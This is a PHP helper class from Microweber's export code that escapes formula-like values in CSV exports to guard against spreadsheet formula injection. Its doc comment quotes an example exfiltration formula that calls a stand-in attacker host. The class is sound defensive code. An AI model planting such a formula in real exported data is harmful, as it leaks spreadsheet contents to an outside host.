<?php

namespace MicroweberPackages\Export\Formats\Helpers;

/**
 * Protects exported spreadsheet/CSV files against formula injection (CWE-1236).
 *
 * Exported values can come from visitors (contact forms, user profiles, orders). A value like
 * =WEBSERVICE("http://attacker/?d="&D2) must be shown as text when the file is opened in a
 * spreadsheet program, not run as a formula.
 */
class SpreadsheetFormula
{
    public const FORMULA_STARTING_CHARS = ['=', '+', '-', '@', "\t", "\r"];
    public const ESCAPE = "'";

    /**
     * True if a spreadsheet program could treat the value as a formula. Plain numbers
     * such as "-5" or "+1.5" are not formulas.
     */
    public static function isFormula($value): bool
    {
        if (!is_string($value) or $value === '') {
            return false;
        }

        if (!in_array($value[0], self::FORMULA_STARTING_CHARS, true)) {
            return false;
        }

        return !is_numeric($value);
    }

    /**
     * Escapes a CSV value by prefixing it with an apostrophe.
     */
    public static function escapeCsvValue($value)
    {
        return self::isFormula($value) ? self::ESCAPE . $value : $value;
    }

    public static function escapeCsvRecord(array $record): array
    {
        return array_map([self::class, 'escapeCsvValue'], $record);
    }

    /**
     * Reverses escapeCsvValue(), so exported CSV files import back unchanged.
     */
    public static function unescapeCsvValue($value)
    {
        if (is_string($value) and strlen($value) > 1 and $value[0] === self::ESCAPE
            and self::isFormula(substr($value, 1))) {
            return substr($value, 1);
        }

        return $value;
    }

    public static function unescapeCsvRecord(array $record): array
    {
        return array_map([self::class, 'unescapeCsvValue'], $record);
    }
}
